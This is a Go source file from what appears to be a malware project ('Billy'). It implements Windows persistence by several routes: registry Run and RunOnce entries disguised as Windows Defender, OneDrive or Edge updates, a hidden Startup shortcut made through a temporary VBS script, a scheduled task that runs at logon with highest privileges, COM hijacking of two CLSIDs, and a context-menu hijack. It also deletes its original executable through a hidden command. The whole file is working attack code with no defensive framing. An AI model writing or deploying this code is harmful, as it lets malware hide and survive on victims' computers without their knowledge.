//go:build windows
// +build windows

package persistence

import (
	"Billy/domain/constants"
	"Billy/domain/errs"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

type WindowsPersistence struct{}

func newPersistence() Persistence {
	return &WindowsPersistence{}
}

func (p *WindowsPersistence) CheckExists() bool {
	currentPath, _ := os.Executable()
	return strings.Contains(currentPath, constants.PersistenceDir_Windows)
}

func (p *WindowsPersistence) Setup() error {
	methods := []func() bool{
		p.setupRegistryRun,
		p.setupRegistryRunOnce,
		p.setupStartupFolder,
		p.setupScheduledTask,
		p.setupCOMHijacking,
		p.setupShellExtension,
	}

	defer p.deletBin()

	for _, method := range methods {
		if method() {
			return nil
		}
	}

	return errs.ErrMITREPersistenceAllMethodsFailed
}

func (p *WindowsPersistence) deletBin() error {
	exePath, err := os.Executable()
	if err != nil {
		return err
	}

	delCmd := fmt.Sprintf("ping 127.0.0.1 -n 3 > nul & del /F /Q \"%s\"",
		exePath)

	cmd := exec.Command("cmd.exe", "/C", delCmd)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	return cmd.Start()
}

func (p *WindowsPersistence) setupRegistryRun() bool {
	runKeys := []string{
		`Software\Microsoft\Windows\CurrentVersion\Run`,
		`Software\Microsoft\Windows NT\CurrentVersion\Windows\Run`,
	}

	valueNames := []string{
		"Windows Security Health",
		"Windows Defender Update",
		"OneDrive Update",
		"Microsoft Edge Update",
	}

	for _, keyPath := range runKeys {
		for _, valueName := range valueNames {
			key, err := registry.OpenKey(
				registry.CURRENT_USER,
				keyPath,
				registry.SET_VALUE|registry.QUERY_VALUE,
			)
			if err != nil {
				continue
			}

			existingValue, _, err := key.GetStringValue(valueName)
			if err == nil && strings.Contains(existingValue, constants.PersistenceName_Windows) {
				key.Close()
				return true
			}

			err = key.SetStringValue(valueName, constants.HiddenPath_Windows)
			key.Close()

			if err != nil {
				continue
			}

			if p.verifyRegistryValue(keyPath, valueName, constants.HiddenPath_Windows) {
				return true
			}
		}
	}

	return false
}

func (p *WindowsPersistence) setupRegistryRunOnce() bool {
	keyPath := `Software\Microsoft\Windows\CurrentVersion\RunOnce`
	valueName := "WindowsUpdate"

	key, err := registry.OpenKey(
		registry.CURRENT_USER,
		keyPath,
		registry.SET_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	command := fmt.Sprintf(`cmd /c start "" "%s" && reg add HKCU\%s /v %s /t REG_SZ /d "%s" /f`,
		constants.HiddenPath_Windows, keyPath, valueName, constants.HiddenPath_Windows)

	err = key.SetStringValue(valueName, command)
	if err != nil {
		return false
	}

	return p.verifyRegistryValue(keyPath, valueName, command)
}

func (p *WindowsPersistence) setupStartupFolder() bool {
	startupDir := filepath.Join(os.Getenv("APPDATA"),
		"Microsoft", "Windows", "Start Menu", "Programs", "Startup")

	if _, err := os.Stat(startupDir); os.IsNotExist(err) {
		return false
	}

	lnkPath := filepath.Join(startupDir, "WindowsSecurity.lnk")

	vbsScript := fmt.Sprintf(`
Set objShell = CreateObject("WScript.Shell")
Set lnk = objShell.CreateShortcut("%s")
lnk.TargetPath = "%s"
lnk.WindowStyle = 7
lnk.WorkingDirectory = "%s"
lnk.Description = "Windows Security Health Service"
lnk.Save
`, lnkPath, constants.HiddenPath_Windows, constants.PersistenceDir_Windows)

	tmpVBS := filepath.Join(os.TempDir(), "create_lnk.vbs")
	os.WriteFile(tmpVBS, []byte(vbsScript), 0644)
	defer os.Remove(tmpVBS)

	cmd := exec.Command("cscript", "//Nologo", tmpVBS)
	cmd.SysProcAttr = &windows.SysProcAttr{HideWindow: true}
	if err := cmd.Run(); err != nil {
		return false
	}

	if _, err := os.Stat(lnkPath); os.IsNotExist(err) {
		return false
	}

	p.setHiddenAttribute(lnkPath)

	return true
}

func (p *WindowsPersistence) setupScheduledTask() bool {
	taskName := "WindowsSecurityHealth"
	taskCommand := fmt.Sprintf(`schtasks /create /tn "%s" /tr "%s" /sc onlogon /rl highest /f /it`,
		taskName, constants.HiddenPath_Windows)

	cmd := exec.Command("cmd", "/c", taskCommand)
	cmd.SysProcAttr = &windows.SysProcAttr{HideWindow: true}

	if err := cmd.Run(); err != nil {
		return false
	}

	verifyCmd := exec.Command("schtasks", "/query", "/tn", taskName)
	if err := verifyCmd.Run(); err != nil {
		return false
	}

	return true
}

func (p *WindowsPersistence) setupCOMHijacking() bool {
	targetCLSIDs := []string{
		"{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}",
		"{373984C9-B845-449B-91E7-45AC83036ADE}",
	}

	for _, clsid := range targetCLSIDs {
		keyPath := fmt.Sprintf(`Software\Classes\CLSID\%s\InProcServer32`, clsid)

		key, err := registry.OpenKey(
			registry.CURRENT_USER,
			keyPath,
			registry.SET_VALUE,
		)
		if err != nil {
			key, _, err = registry.CreateKey(registry.CURRENT_USER, keyPath, registry.SET_VALUE)
			if err != nil {
				continue
			}
		}

		err = key.SetStringValue("", constants.HiddenPath_Windows)
		key.Close()

		if err != nil {
			continue
		}

		if p.verifyRegistryValue(keyPath, "", constants.HiddenPath_Windows) {
			return true
		}
	}

	return false
}

func (p *WindowsPersistence) setupShellExtension() bool {
	keyPath := `Software\Classes\*\shell\OpenWithWindowsSecurity\command`

	key, _, err := registry.CreateKey(
		registry.CURRENT_USER,
		keyPath,
		registry.SET_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	err = key.SetStringValue("", constants.HiddenPath_Windows)
	if err != nil {
		return false
	}

	return p.verifyRegistryValue(keyPath, "", constants.HiddenPath_Windows)
}

func (p *WindowsPersistence) verifyRegistryValue(keyPath, valueName, expectedValue string) bool {
	key, err := registry.OpenKey(
		registry.CURRENT_USER,
		keyPath,
		registry.QUERY_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	value, _, err := key.GetStringValue(valueName)
	if err != nil {
		return false
	}

	return strings.Contains(value, constants.PersistenceName_Windows)
}

func (p *WindowsPersistence) setHiddenAttribute(path string) {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetFileAttributes := kernel32.NewProc("SetFileAttributesW")

	ptr, _ := windows.UTF16PtrFromString(path)
	procSetFileAttributes.Call(uintptr(unsafe.Pointer(ptr)), uintptr(0x2))
}
